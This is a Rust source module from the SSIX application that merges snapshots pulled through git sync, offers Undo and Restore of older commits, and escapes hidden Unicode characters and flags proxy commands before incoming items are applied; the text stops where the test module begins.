//! Bringing a pulled snapshot into SSIX's own data.
//!
//! Three versions are compared, item by item: the snapshot this computer last
//! had in common with the repository (`base`), the one at HEAD (`theirs`) and
//! the data here (`mine`). Changed only there: taken. Changed only here: kept.
//! Changed in both: the user picks, and here wins unless they say otherwise.
//! Sync stops while something waits, as its export would write this computer's
//! data over it. Undo and Restore of an older commit are the same merge, with
//! other commits in the place of `base` and `theirs` ([`past`]).

use super::*;
use crate::commands::{connections, credentials, scripts, settings, snippets};
use crate::models::{Connection, Credential, CURRENT_SCHEMA_VERSION};
use crate::ssh_config::import::{on_network, NETWORK_KEY_RISK};
use crate::storage::backup::{self, BackupInfo, BackupReason};
use crate::storage::backup_diff::{
    field_changes, field_changes_within, list_changes, ChangeKind, FieldChange, ItemChange,
};
use serde_json::{Map, Value};
use std::collections::{BTreeSet, HashSet};
use std::sync::Mutex;

/// The commit whose snapshot this computer has taken in or written, in the git
/// directory beside [`LAST_EXPORT_RECORD`].
const LAST_IMPORT_RECORD: &str = "ssix-sync-last-import";

/// The first schema whose builds read the snapshot back. An older one writes its
/// own data over everyone else's, so what its snapshot lacks was not deleted there.
const FIRST_IMPORTING_SCHEMA: u32 = 5;

/// Settings about this computer: never taken in, and left out of the export.
const LOCAL_SETTINGS: [&str; 5] = [
    "git_sync_repo_path",
    "git_sync_remote",
    "git_sync_branch",
    "git_sync_pull_on_start",
    "session_log_dir",
];

/// Settings rows: what comes in by itself, and what was changed on both sides.
const SETTINGS_TAKEN: &str = "settings/taken";
const SETTINGS_BOTH: &str = "settings/both";

#[derive(Debug, Clone, Serialize)]
#[cfg_attr(test, derive(TS))]
#[cfg_attr(test, ts(export, export_to = "../../src/types/generated/"))]
pub struct IncomingChange {
    /// Names the change in `GitSyncApplyInput::take`.
    pub key: String,
    /// `now` is this computer's value, `restored` the repository's.
    pub item: ItemChange,
    /// Changed here too: this computer's version stays unless it is taken.
    pub both_changed: bool,
    /// What to know before it comes in.
    pub notes: Vec<String>,
}

#[derive(Debug, Serialize)]
#[cfg_attr(test, derive(TS))]
#[cfg_attr(test, ts(export, export_to = "../../src/types/generated/"))]
pub struct GitSyncIncoming {
    pub changes: Vec<IncomingChange>,
    /// What was compared. Applying is refused once any of it has changed.
    pub token: String,
}

/// An older commit to go back to, or to take back.
#[derive(Debug, Clone, Deserialize)]
#[cfg_attr(test, derive(TS))]
#[cfg_attr(test, ts(export, export_to = "../../src/types/generated/"))]
pub struct GitSyncPast {
    /// Its full id.
    pub commit: String,
    pub action: GitSyncPastAction,
}

#[derive(Debug, Clone, Copy, PartialEq, Deserialize)]
#[cfg_attr(test, derive(TS))]
#[cfg_attr(test, ts(export, export_to = "../../src/types/generated/"))]
#[serde(rename_all = "snake_case")]
pub enum GitSyncPastAction {
    /// Take back what that commit changed; what came after it stays.
    Undo,
    /// Everything as it was at that commit.
    Restore,
}

#[derive(Debug, Deserialize)]
#[cfg_attr(test, derive(TS))]
#[cfg_attr(test, ts(export, export_to = "../../src/types/generated/"))]
pub struct GitSyncApplyInput {
    /// What the list was made from; `None` for what was pulled.
    #[cfg_attr(test, ts(optional))]
    pub past: Option<GitSyncPast>,
    pub token: String,
    /// The changes made on both sides to take from the repository, by `key`.
    pub take: Vec<String>,
}

/// Items by `list/id`, and the settings by name.
#[derive(Default)]
struct View {
    items: HashMap<String, Value>,
    settings: Map<String, Value>,
}

const LISTS: [&str; 4] = ["connections", "credentials", "scripts", "snippets"];

/// `data` as it is compared: no secret, nor whether there is one, and nothing
/// about this computer.
fn view(data: &AppData) -> Result<View, String> {
    let mut data = data.clone();
    data.credentials
        .iter_mut()
        .for_each(credentials::redact_secrets);
    let value = serde_json::to_value(&data).map_err(|e| e.to_string())?;
    let mut view = View::default();
    for list in LISTS {
        for item in value[list].as_array().into_iter().flatten() {
            let id = item["id"].as_str().unwrap_or_default();
            view.items
                .entry(format!("{list}/{id}"))
                .or_insert_with(|| item.clone());
        }
    }
    view.settings = value["settings"].as_object().cloned().unwrap_or_default();
    for key in LOCAL_SETTINGS {
        view.settings.remove(key);
    }
    Ok(view)
}

#[derive(Debug, Clone, Copy, PartialEq)]
enum Decision {
    Keep,
    Take,
    Ask,
}

/// `base` is `None` when nothing is known to have been in common: nothing is
/// removed then, and whatever differs is asked about.
fn decide(base: Option<Option<&Value>>, mine: Option<&Value>, theirs: Option<&Value>) -> Decision {
    if mine == theirs {
        return Decision::Keep;
    }
    match base {
        None if mine.is_none() => Decision::Take,
        None if theirs.is_none() => Decision::Keep,
        None => Decision::Ask,
        Some(base) if base == theirs => Decision::Keep,
        Some(base) if base == mine => Decision::Take,
        Some(_) => Decision::Ask,
    }
}

/// The snapshot at HEAD and what it is compared with.
struct Pulled {
    commit: String,
    theirs: AppData,
    theirs_view: View,
    base: Option<View>,
    /// Of the two snapshots, for the token.
    compared: String,
}

impl Pulled {
    fn item(&self, mine: &View, key: &str) -> Decision {
        decide(
            self.base.as_ref().map(|base| base.items.get(key)),
            mine.items.get(key),
            self.theirs_view.items.get(key),
        )
    }

    /// The two sidebar lists are one choice: a view moved between them must
    /// not end up in both, nor in neither.
    fn setting(&self, mine: &View, key: &str) -> Decision {
        let of = |view: &View| match key {
            "sidebar_top" | "sidebar_bottom" => Some(serde_json::json!([
                view.settings.get("sidebar_top"),
                view.settings.get("sidebar_bottom")
            ])),
            _ => view.settings.get(key).cloned(),
        };
        let base = self.base.as_ref().map(of);
        decide(
            base.as_ref().map(Option::as_ref),
            of(mine).as_ref(),
            of(&self.theirs_view).as_ref(),
        )
    }

    fn token(&self, mine: &View) -> Result<String, String> {
        // `Map` and `BTreeSet` are sorted, a `HashMap` is not.
        let items: std::collections::BTreeMap<_, _> = mine.items.iter().collect();
        let mine = serde_json::to_string(&(items, &mine.settings)).map_err(|e| e.to_string())?;
        Ok(sha256_hex(format!("{}\n{mine}", self.compared).as_bytes()))
    }
}

pub(super) fn snapshot_at(repo_path: &Path, commit: &str) -> Option<String> {
    super::committed_blob(repo_path, &format!("{commit}:{EXPORT_DIR}/{DATA_FILE}"))
}

/// The snapshot `commit` holds; `commit` comes from the page.
pub(super) fn snapshot_of(repo_path: &Path, commit: &str) -> Result<AppData, String> {
    Ok(parse(&text_of(repo_path, commit)?)?.0)
}

fn text_of(repo_path: &Path, commit: &str) -> Result<String, String> {
    if !is_commit_id(commit) {
        return Err("Not a commit id".to_string());
    }
    snapshot_at(repo_path, commit).ok_or_else(|| "This commit holds no snapshot".to_string())
}

/// Undo or Restore as a merge. Undo: what that commit changed and is still so
/// here goes back to the commit before; what was changed again since is asked
/// about. Restore: nothing here counts as a change, so all of it comes in.
fn past(repo_path: &Path, past: &GitSyncPast, mine: &AppData) -> Result<Pulled, String> {
    let text = text_of(repo_path, &past.commit)?;
    let (at_commit, _) = parse(&text)?;
    let (theirs, base) = match past.action {
        GitSyncPastAction::Restore => (at_commit, mine.clone()),
        GitSyncPastAction::Undo => {
            let before = snapshot_at(repo_path, &format!("{}^", past.commit)).ok_or_else(|| {
                "This is the first snapshot: there is nothing before it to go back to".to_string()
            })?;
            (parse(&before)?.0, at_commit)
        }
    };
    Ok(Pulled {
        theirs_view: view(&theirs)?,
        base: Some(view(&base)?),
        theirs,
        commit: past.commit.clone(),
        compared: format!("{:?} {}", past.action, past.commit),
    })
}

/// A snapshot as this build's own data, and the schema it was written at. Its
/// secrets stay the markers they are: [`view`] and [`read`] leave them out.
pub(super) fn parse(text: &str) -> Result<(AppData, u32), String> {
    let unreadable = |e: serde_json::Error| {
        format!(
            "The snapshot in the repository cannot be read ({e}). Put back a good \
             {EXPORT_DIR}/{DATA_FILE} in the repository, commit it, then Sync again."
        )
    };
    let value: Value = serde_json::from_str(text).map_err(unreadable)?;
    let version = value["schema_version"].as_u64().unwrap_or(0);
    if version > u64::from(CURRENT_SCHEMA_VERSION) {
        return Err(
            "The snapshot in the repository was made by a newer version of SSIX. \
             Update SSIX here, then Sync again."
                .to_string(),
        );
    }
    let mut data: AppData = serde_json::from_value(value).map_err(unreadable)?;
    data.migrate_to_current();
    Ok((data, version as u32))
}

/// `None` when the snapshot at HEAD holds nothing this computer has not seen.
fn read(repo_path: &Path) -> Result<Option<Pulled>, String> {
    if !ref_exists(repo_path, "HEAD") {
        return Ok(None);
    }
    let commit = git(repo_path, &["rev-parse", "HEAD"])?
        .stdout
        .trim()
        .to_string();
    let path = format!("{commit}:{EXPORT_DIR}/{DATA_FILE}");
    if !ref_exists(repo_path, &path) {
        return Ok(None);
    }
    let text = snapshot_at(repo_path, &commit)
        .ok_or_else(|| "The snapshot in the repository cannot be read".to_string())?;
    let base = match read_record(repo_path) {
        Some(known) => snapshot_at(repo_path, &known),
        // Written by a build from before the record: what it exported last was its own data.
        None => {
            let exported = read_last_export(repo_path);
            let own = exported.get(&format!("{EXPORT_DIR}/{DATA_FILE}"));
            // Or it exported again since, without a commit.
            (own == Some(&sha256_hex(text.as_bytes())) || committed_here(repo_path))
                .then(|| text.clone())
        }
    };
    if base.as_ref() == Some(&text) {
        return Ok(None);
    }
    let (theirs, version) = parse(&text)?;
    let base_view = match &base {
        Some(base)
            if version >= FIRST_IMPORTING_SCHEMA && !older_build_since(repo_path, &commit) =>
        {
            parse(base).and_then(|(data, _)| view(&data)).ok()
        }
        _ => None,
    };
    Ok(Some(Pulled {
        theirs_view: view(&theirs)?,
        compared: sha256_hex(format!("{text}\n{}", base.unwrap_or_default()).as_bytes()),
        base: base_view,
        theirs,
        commit,
    }))
}

/// The commits of `range` that wrote the snapshot, the last one first.
fn snapshot_commits(repo_path: &Path, options: &[&str], range: &str) -> Result<String, String> {
    let file = format!("{EXPORT_DIR}/{DATA_FILE}");
    let args = [&["rev-list"], options, &[range, "--", &file]].concat();
    Ok(git(repo_path, &args)?.stdout)
}

/// An older build wrote the snapshot between the import recorded here and
/// `head`: what it left out is missing from the newer ones after it too.
fn older_build_since(repo_path: &Path, head: &str) -> bool {
    let Some(known) = read_record(repo_path) else {
        return false;
    };
    let range = format!("{known}..{head}");
    // A git process per commit, and the view asks again after every edit; what
    // two commits hold between them never changes.
    static LAST: Mutex<Option<(String, bool)>> = Mutex::new(None);
    let mut last = LAST.lock().unwrap_or_else(|e| e.into_inner());
    if let Some((_, found)) = last.as_ref().filter(|(of, _)| *of == range) {
        return *found;
    }
    // Not known: as if it had. That costs a question, never an item.
    let Ok(commits) = snapshot_commits(repo_path, &["--full-history"], &range) else {
        return true;
    };
    let found = commits.lines().any(|commit| {
        snapshot_at(repo_path, commit)
            .and_then(|text| parse(&text).ok())
            .is_some_and(|(_, version)| version < FIRST_IMPORTING_SCHEMA)
    });
    *last = Some((range, found));
    found
}

/// The last commit of the snapshot was made in this repository, which holds
/// this computer's data then, and not pulled: git's log of HEAD says which.
fn committed_here(repo_path: &Path) -> bool {
    let Ok(last) = snapshot_commits(repo_path, &["-1"], "HEAD") else {
        return false;
    };
    git(repo_path, &["log", "-g", "--format=%H %gs", "HEAD"]).is_ok_and(|log| {
        log.stdout
            .lines()
            .filter_map(|line| line.split_once(' '))
            .any(|(commit, action)| {
                commit == last.trim()
                    && ["commit:", "commit (initial):", "commit (amend):"]
                        .iter()
                        .any(|made| action.starts_with(made))
            })
    })
}

fn is_commit_id(text: &str) -> bool {
    text.len() >= 40 && text.chars().all(|c| c.is_ascii_hexdigit())
}

fn record_path(repo_path: &Path) -> Result<PathBuf, String> {
    let output = git(repo_path, &["rev-parse", "--git-path", LAST_IMPORT_RECORD])?;
    Ok(repo_path.join(output.stdout.trim_end()))
}

/// Only a full commit id: anything else in the file is no record.
fn read_record(repo_path: &Path) -> Option<String> {
    let text = fs::read_to_string(record_path(repo_path).ok()?).ok()?;
    let commit = text.trim();
    is_commit_id(commit).then(|| commit.to_string())
}

/// From here on `commit` is what both sides have in common. Not being able to
/// say so costs a question next time, never a change.
fn record(repo_path: &Path, commit: &str) {
    let written = record_path(repo_path)
        .and_then(|path| storage::atomic_write(&path, commit.as_bytes(), None));
    if let Err(e) = written {
        crate::logs::log_local(
            "warn",
            "git-sync",
            format!("Could not record the import: {e}"),
        );
    }
}

/// This computer's data was just committed: HEAD holds it.
pub(super) fn record_head(repo_path: &Path) {
    if let Ok(head) = git(repo_path, &["rev-parse", "HEAD"]) {
        record(repo_path, head.stdout.trim());
    }
}

/// The branches went apart and Sync combines them. What both sides had in common
/// is then where they parted: counted from this computer's own commit, its
/// changes would read as undone by the remote's snapshot. With no such commit
/// (two repositories begun apart) nothing is in common, and nothing is removed.
pub(super) fn record_fork(repo_path: &Path, fork: Option<&str>) -> Result<(), String> {
    let path = record_path(repo_path)?;
    match fork {
        Some(fork) => storage::atomic_write(&path, fork.as_bytes(), None),
        None => fs::remove_file(&path).or_else(|e| match e.kind() {
            std::io::ErrorKind::NotFound => Ok(()),
            _ => Err(e.to_string()),
        }),
    }
}

/// How many pulled changes wait for the user. Reads only.
pub(super) fn waiting(repo_path: &Path, data: &AppData) -> Result<usize, String> {
    let Some(pulled) = read(repo_path)? else {
        return Ok(0);
    };
    Ok(changes(&pulled, data)?.len())
}

/// [`waiting`] for an action about to export or that has just pulled: with
/// nothing to bring in, HEAD is what both sides have in common.
pub(super) fn settle(repo_path: &Path, data: &AppData) -> Result<usize, String> {
    let waiting = waiting(repo_path, data)?;
    if waiting == 0 {
        record_head(repo_path);
    }
    Ok(waiting)
}

/// The snapshot this computer's own changes count from, while others wait to
/// come in: against HEAD, each of those would read as undone here.
pub(super) fn own_base(repo_path: &Path, data: &AppData) -> Option<String> {
    if waiting(repo_path, data).ok()? == 0 {
        return None;
    }
    snapshot_at(repo_path, &read_record(repo_path)?)
}

/// `mine` with what comes in. `take` answers for the changes made on both sides.
/// Returns also the keys of the items that came from the repository.
fn merged(
    pulled: &Pulled,
    mine: &AppData,
    take: &dyn Fn(&str) -> bool,
) -> Result<(AppData, HashSet<String>), String> {
    let mine_view = view(mine)?;
    let takes = |key: &str| match pulled.item(&mine_view, key) {
        Decision::Keep => false,
        Decision::Take => true,
        Decision::Ask => take(key),
    };
    let mut came = HashSet::new();

    // In the repository's order, what only this computer has at the end: two
    // computers that hold the same items then export the same file.
    fn list<T: Clone>(
        name: &str,
        (mine, theirs): (&[T], &[T]),
        id: fn(&T) -> &str,
        takes: &dyn Fn(&str) -> bool,
        came: &mut HashSet<String>,
    ) -> Vec<T> {
        let mut result = Vec::new();
        let mut seen = HashSet::new();
        for item in theirs.iter().chain(mine) {
            if !seen.insert(id(item)) {
                continue;
            }
            let key = format!("{name}/{}", id(item));
            let from = if takes(&key) { theirs } else { mine };
            if let Some(chosen) = from.iter().find(|other| id(other) == id(item)) {
                if takes(&key) {
                    came.insert(key);
                }
                result.push(chosen.clone());
            }
        }
        result
    }
    let mut theirs = pulled.theirs.clone();
    theirs
        .credentials
        .iter_mut()
        .for_each(credentials::redact_secrets);
    let theirs = &theirs;
    let mut data = AppData {
        schema_version: mine.schema_version,
        connections: list(
            "connections",
            (&mine.connections, &theirs.connections),
            |c| &c.id,
            &takes,
            &mut came,
        ),
        credentials: list(
            "credentials",
            (&mine.credentials, &theirs.credentials),
            |c| &c.id,
            &takes,
            &mut came,
        ),
        scripts: list(
            "scripts",
            (&mine.scripts, &theirs.scripts),
            |s| &s.id,
            &takes,
            &mut came,
        ),
        snippets: list(
            "snippets",
            (&mine.snippets, &theirs.snippets),
            |s| &s.id,
            &takes,
            &mut came,
        ),
        settings: merged_settings(pulled, mine, &mine_view, take(SETTINGS_BOTH))?,
    };

    // A credential removed on one side and used by a connection of the other stays.
    let used: BTreeSet<String> = data
        .connections
        .iter()
        .flat_map(|c| c.credential_ids().map(str::to_string))
        .collect();
    for id in &used {
        if data.credentials.iter().any(|c| c.id == *id) {
            continue;
        }
        let here = mine.credentials.iter().find(|c| c.id == *id);
        let there = || theirs.credentials.iter().find(|c| c.id == *id);
        if let Some(credential) = here.or_else(there) {
            if here.is_none() {
                came.insert(format!("credentials/{id}"));
            }
            data.credentials.push(credential.clone());
        }
    }
    data.drop_dangling_credential_refs();
    // No screen lists a connection's own login: one left unused could never be removed.
    data.credentials
        .retain(|c| !c.is_private || used.contains(&c.id));

    free_names(&mut data, &came);
    Ok((data, came))
}

/// Two computers can each have made an item of the same name: the one that
/// comes in gets a number.
fn free_names(data: &mut AppData, came: &HashSet<String>) {
    fn list(name: &str, items: Vec<(&str, &mut String)>, came: &HashSet<String>) {
        let (incoming, here): (Vec<_>, Vec<_>) = items
            .into_iter()
            .partition(|(id, _)| came.contains(&format!("{name}/{id}")));
        let mut taken: HashSet<String> = here.iter().map(|(_, n)| n.trim().to_string()).collect();
        for (_, item) in incoming {
            let original = item.trim().to_string();
            let mut number = 2;
            while !taken.insert(item.trim().to_string()) {
                let suffix = format!(" ({number})");
                let room = crate::commands::MAX_NAME_CHARS - suffix.chars().count();
                *item = original.chars().take(room).collect::<String>() + &suffix;
                number += 1;
            }
        }
    }
    list(
        "connections",
        data.connections
            .iter_mut()
            .map(|c| (c.id.as_str(), &mut c.name))
            .collect(),
        came,
    );
    list(
        "credentials",
        data.credentials
            .iter_mut()
            .filter(|c| !c.is_private)
            .map(|c| (c.id.as_str(), &mut c.name))
            .collect(),
        came,
    );
    list(
        "scripts",
        data.scripts
            .iter_mut()
            .map(|s| (s.id.as_str(), &mut s.name))
            .collect(),
        came,
    );
    list(
        "snippets",
        data.snippets
            .iter_mut()
            .map(|s| (s.id.as_str(), &mut s.name))
            .collect(),
        came,
    );
}

fn setting_names(pulled: &Pulled, mine: &View) -> BTreeSet<String> {
    let (mine, theirs) = (&mine.settings, &pulled.theirs_view.settings);
    mine.keys().chain(theirs.keys()).cloned().collect()
}

fn merged_settings(
    pulled: &Pulled,
    mine: &AppData,
    mine_view: &View,
    take_both: bool,
) -> Result<AppSettings, String> {
    let mut settings = match serde_json::to_value(&mine.settings) {
        Ok(Value::Object(settings)) => settings,
        _ => return Err("Settings could not be read".to_string()),
    };
    for key in setting_names(pulled, mine_view) {
        let take = match pulled.setting(mine_view, &key) {
            Decision::Keep => false,
            Decision::Take => true,
            Decision::Ask => take_both,
        };
        if !take {
            continue;
        }
        match pulled.theirs_view.settings.get(&key) {
            Some(value) => settings.insert(key, value.clone()),
            // Left out of the JSON when it is unset.
            None => settings.remove(&key),
        };
    }
    serde_json::from_value(Value::Object(settings)).map_err(|e| e.to_string())
}

/// What an item saved from its form passes, for each item that came in.
fn check(data: &mut AppData, came: &HashSet<String>) -> Result<(), String> {
    let refused = |name: &str, e: String| {
        format!("\"{name}\" in the repository cannot be brought in: {e}. Nothing was changed.")
    };
    let is_new = |list: &str, id: &str| came.contains(&format!("{list}/{id}"));

    for index in 0..data.connections.len() {
        let connection = &data.connections[index];
        if is_new("connections", &connection.id) {
            let checked = connections::checked_import(data, connection)
                .map_err(|e| refused(&connection.name, e))?;
            data.connections[index] = checked;
        }
    }
    for credential in &data.credentials {
        if is_new("credentials", &credential.id) {
            credentials::check_import(credential).map_err(|e| refused(&credential.name, e))?;
        }
    }
    for script in &data.scripts {
        if is_new("scripts", &script.id) {
            scripts::check_import(&data.scripts, script).map_err(|e| refused(&script.name, e))?;
        }
    }
    for snippet in &data.snippets {
        if is_new("snippets", &snippet.id) {
            snippets::check_import(&data.snippets, snippet)
                .map_err(|e| refused(&snippet.name, e))?;
        }
    }
    settings::check_settings(&data.settings).map_err(|e| refused("settings", e))
}

/// Every change that comes in or asks, by list then name.
fn changes(pulled: &Pulled, mine: &AppData) -> Result<Vec<IncomingChange>, String> {
    let mine_view = view(mine)?;
    let (result, _) = merged(pulled, mine, &|_| false)?;
    let mut changes = Vec::new();

    let keys: BTreeSet<&String> = mine_view
        .items
        .keys()
        .chain(pulled.theirs_view.items.keys())
        .collect();
    for key in keys {
        let decision = pulled.item(&mine_view, key);
        let (list, id) = key.split_once('/').unwrap_or_default();
        let (here, there) = (mine_view.items.get(key), pulled.theirs_view.items.get(key));
        let stays = there.is_none() && result.credentials.iter().any(|c| c.id == id);
        // Removed there and still used here: it stays, and nobody has to decide.
        if decision == Decision::Keep || (list == "credentials" && stays) {
            continue;
        }
        let one = |side: Option<&Value>| side.cloned().into_iter().collect::<Vec<_>>();
        let Some(mut item) = list_changes(list, &one(here), &one(there)).pop() else {
            continue;
        };
        if let Some(there) = there {
            item.fields = whole_fields(id, (here, there), (&pulled.theirs, mine));
        }
        if list == "credentials" {
            if let Some(user) =
                private_login_of(&pulled.theirs, id).or_else(|| private_login_of(mine, id))
            {
                item.name = format!("Login of {user}");
            }
        }
        item.name = visible(&item.name);
        changes.push(IncomingChange {
            notes: notes(list, id, mine, &pulled.theirs, &result)
                .iter()
                .map(|note| visible(note))
                .collect(),
            key: key.clone(),
            item,
            both_changed: decision == Decision::Ask,
        });
    }
    changes.sort_by_key(|c| (c.item.list.clone(), c.item.name.to_lowercase()));

    for (key, wanted) in [
        (SETTINGS_TAKEN, Decision::Take),
        (SETTINGS_BOTH, Decision::Ask),
    ] {
        let only = |view: &View| -> Map<String, Value> {
            view.settings
                .iter()
                .filter(|(name, _)| pulled.setting(&mine_view, name) == wanted)
                .map(|(name, value)| (name.clone(), value.clone()))
                .collect()
        };
        let fields = field_changes(&only(&mine_view), &only(&pulled.theirs_view));
        if !fields.is_empty() {
            changes.push(IncomingChange {
                key: key.to_string(),
                item: ItemChange {
                    list: "settings".to_string(),
                    name: "settings".to_string(),
                    change: ChangeKind::Changed,
                    fields,
                },
                both_changed: wanted == Decision::Ask,
                notes: Vec::new(),
            });
        }
    }
    Ok(changes)
}

/// `text` with the characters that do not show, or that reorder what is around
/// them, written out: code must not read as something else than what runs.
pub(crate) fn visible(text: &str) -> String {
    let hidden = |c: char| {
        (c.is_control() && c != '\n' && c != '\t')
            || matches!(
                c,
                // Unicode's default ignorable characters and its format ones, and a blank.
                '\u{ad}' | '\u{34f}' | '\u{600}'..='\u{605}' | '\u{61c}' | '\u{6dd}' | '\u{70f}'
                | '\u{890}'..='\u{891}' | '\u{8e2}' | '\u{115f}'..='\u{1160}'
                | '\u{17b4}'..='\u{17b5}' | '\u{180b}'..='\u{180f}' | '\u{200b}'..='\u{200f}'
                | '\u{2028}'..='\u{202e}' | '\u{2060}'..='\u{206f}' | '\u{2800}' | '\u{3164}'
                | '\u{fe00}'..='\u{fe0f}' | '\u{feff}' | '\u{ffa0}' | '\u{fff0}'..='\u{fffb}'
                | '\u{110bd}' | '\u{110cd}' | '\u{13430}'..='\u{1343f}'
                | '\u{1bca0}'..='\u{1bca3}' | '\u{1d173}'..='\u{1d17a}'
                | '\u{e0000}'..='\u{e0fff}'
            )
    };
    let mut shown = String::with_capacity(text.len());
    for c in text.chars() {
        match hidden(c) {
            true => shown.extend(c.escape_unicode()),
            false => shown.push(c),
        }
    }
    shown
}

/// Everything that comes in with an item, none of it cut: this list is what the
/// user goes by before Apply, and whoever can write to the repository could hide
/// a line of code past a cut. Of a new item, what it has set.
fn whole_fields(
    item_id: &str,
    (here, there): (Option<&Value>, &Value),
    (theirs, mine): (&AppData, &AppData),
) -> Vec<FieldChange> {
    let empty = Map::new();
    let of = |value: Option<&Value>| value.and_then(Value::as_object).cloned();
    let there = of(Some(there)).unwrap_or_default();
    let now = of(here);
    let mut fields = field_changes_within(now.as_ref().unwrap_or(&empty), &there, usize::MAX);
    if now.is_none() {
        fields.retain(|f| {
            let unset = match there.get(&f.field) {
                Some(Value::Array(items)) => items.is_empty(),
                Some(Value::String(text)) => text.is_empty(),
                Some(value) => value.is_null() || *value == Value::Bool(false),
                None => true,
            };
            !unset && !f.secret && f.field != "id" && f.field != "name"
        });
    }
    // Which login goes to which host is what to look at; an id does not say it.
    // As it is called here: the repository could give a login saved here another name.
    // Nor may a login typed for one connection pass for another's own.
    let label = |c: &Credential| {
        let mut others = mine.connections.iter().filter(|o| o.id != item_id);
        match others.find(|o| o.credential_ids().any(|id| id == c.id)) {
            _ if !c.is_private => c.name.clone(),
            Some(owner) => format!("the login of {}, {}", owner.name, c.username),
            None => format!("its own login, {}", c.username),
        }
    };
    let named = |id: String| {
        let of = |data: &AppData| data.credentials.iter().find(|c| c.id == id).map(label);
        of(mine)
            .or_else(|| of(theirs).map(|name| format!("{name} (from the repository)")))
            .unwrap_or(id)
    };
    for field in &mut fields {
        if field.field.ends_with("credential_id") {
            field.now = field.now.take().map(named);
            field.restored = field.restored.take().map(named);
        }
        field.now = field.now.take().map(|text| visible(&text));
        field.restored = field.restored.take().map(|text| visible(&text));
    }
    fields
}

/// The connection whose own login the credential `id` is: its name is an id nobody typed.
pub(super) fn private_login_of<'a>(data: &'a AppData, id: &str) -> Option<&'a str> {
    data.credentials
        .iter()
        .find(|c| c.id == id && c.is_private)?;
    data.connections
        .iter()
        .find(|c| c.credential_ids().any(|used| used == id))
        .map(|c| c.name.as_str())
}

fn notes(list: &str, id: &str, mine: &AppData, theirs: &AppData, result: &AppData) -> Vec<String> {
    let mut notes = Vec::new();
    if list == "connections" {
        let find = |data: &AppData| -> Option<Connection> {
            data.connections.iter().find(|c| c.id == id).cloned()
        };
        let (here, there) = (find(mine), find(theirs));
        let command = there.as_ref().and_then(|c| c.proxy_command.clone());
        if command.is_some() && command != here.and_then(|c| c.proxy_command) {
            notes.push(format!(
                "Its proxy command runs on this computer: {}",
                command.unwrap_or_default()
            ));
        }
    }
    if list == "credentials" {
        let find = |data: &AppData| -> Option<Credential> {
            data.credentials.iter().find(|c| c.id == id).cloned()
        };
        // What has to be typed here: a password, or a key that is not a file.
        let secret = |c: &Credential| match &c.kind {
            CredentialKind::Password { .. } => Some("password"),
            CredentialKind::SshKey {
                private_key_path: None,
                ..
            } => Some("key"),
            _ => None,
        };
        // A key file on a network share: opening it reaches out to another computer.
        let key_path = |c: &Credential| match &c.kind {
            CredentialKind::SshKey {
                private_key_path: Some(path),
                ..
            } => Some(path.clone()),
            _ => None,
        };
        let path = find(theirs).as_ref().and_then(key_path);
        if path.as_deref().is_some_and(on_network) && path != find(mine).as_ref().and_then(key_path)
        {
            notes.push(NETWORK_KEY_RISK.to_string());
        }
        let here = find(mine).as_ref().and_then(secret);
        if let Some(what) = find(theirs).as_ref().and_then(secret) {
            if here != Some(what) {
                notes.push(format!(
                    "Its {what} is never in the repository: type it in Credentials."
                ));
            }
        }
    }
    // In the result under another name than the repository's: the name was taken.
    let name = |data: &AppData| -> Option<String> {
        match list {
            "connections" => data
                .connections
                .iter()
                .find(|i| i.id == id)
                .map(|i| &i.name),
            "credentials" => data
                .credentials
                .iter()
                .find(|i| i.id == id)
                .map(|i| &i.name),
            "scripts" => data.scripts.iter().find(|i| i.id == id).map(|i| &i.name),
            _ => data.snippets.iter().find(|i| i.id == id).map(|i| &i.name),
        }
        .cloned()
    };
    if let (None, Some(there), Some(now)) = (name(mine), name(theirs), name(result)) {
        if there != now {
            notes.push(format!("The name is taken here: it comes in as {now}."));
        }
    }
    notes
}

/// What was pulled, or what Undo or Restore of an older commit would do here.
pub(crate) fn git_sync_incoming_sync(past: Option<GitSyncPast>) -> Result<GitSyncIncoming, String> {
    let (data, repo_path) = require_configured_repo()?;
    incoming_in(&repo_path, &data, past.as_ref())
}

pub(crate) fn incoming_in(
    repo_path: &Path,
    data: &AppData,
    from: Option<&GitSyncPast>,
) -> Result<GitSyncIncoming, String> {
    let found = match from {
        Some(from) => Some(past(repo_path, from, data)?),
        None => read(repo_path)?,
    };
    let Some(pulled) = found else {
        return Ok(GitSyncIncoming {
            changes: Vec::new(),
            token: String::new(),
        });
    };
    Ok(GitSyncIncoming {
        changes: changes(&pulled, data)?,
        token: pulled.token(&view(data)?)?,
    })
}

/// Where a credential's secret is. One that changes has no use for what was
/// saved here: the login would go on with the old key.
fn secret_place(kind: &CredentialKind) -> u8 {
    match kind {
        CredentialKind::Password { .. } => 0,
        CredentialKind::SshKey {
            private_key_path: None,
            ..
        } => 1,
        CredentialKind::SshKey { .. } => 2,
        CredentialKind::Agent { .. } => 3,
    }
}

pub(crate) fn git_sync_apply_sync(input: GitSyncApplyInput) -> Result<BackupInfo, String> {
    let (data, repo_path) = require_configured_repo()?;
    let stale = || {
        "Your data or the repository changed since this list was made. Nothing was changed: \
         look at the list again."
            .to_string()
    };
    let pulled = match &input.past {
        Some(from) => {
            // What is in step now must not read as changed there once it is gone
            // here. Pulled changes still waiting are not settled, and stay so.
            let _ = settle(&repo_path, &data);
            past(&repo_path, from, &data)?
        }
        None => read(&repo_path)?.ok_or_else(stale)?,
    };
    let bring_in = |data: &AppData| -> Result<AppData, String> {
        if pulled.token(&view(data)?)? != input.token {
            return Err(stale());
        }
        let (mut result, came) = merged(&pulled, data, &|key| input.take.iter().any(|k| k == key))?;
        check(&mut result, &came)?;
        Ok(result)
    };
    // Before the backup: a list that is refused leaves none behind.
    let result = bring_in(&data)?;
    let moved = |old: &Credential| {
        let mut now = result.credentials.iter().filter(|c| c.id == old.id);
        now.any(|c| secret_place(&c.kind) != secret_place(&old.kind))
    };
    if data.credentials.iter().any(moved) {
        // Locked, the old key could not be deleted, and would go on being used.
        keychain::live_seal()?;
    }
    let saved = backup::create(BackupReason::BeforeImport)?;
    let outdated = storage::with_data_mut(|data| {
        let result = bring_in(data)?;
        let outdated: Vec<String> = data
            .credentials
            .iter()
            .filter(|old| {
                let same = |c: &Credential| {
                    c.id == old.id && secret_place(&c.kind) == secret_place(&old.kind)
                };
                !result.credentials.iter().any(same)
            })
            .map(|old| old.id.clone())
            .collect();
        *data = result;
        Ok(outdated)
    })?;
    // After the save, as when a credential is deleted.
    for id in &outdated {
        keychain::delete_all_for_credential(id);
    }
    if input.past.is_none() {
        record(&repo_path, &pulled.commit);
    }
    Ok(saved)
}

#[cfg(test)]
mod tests {
    use super::super::tests::{commit_here, data_with, run, Fixture, DATA};
    use super::*;
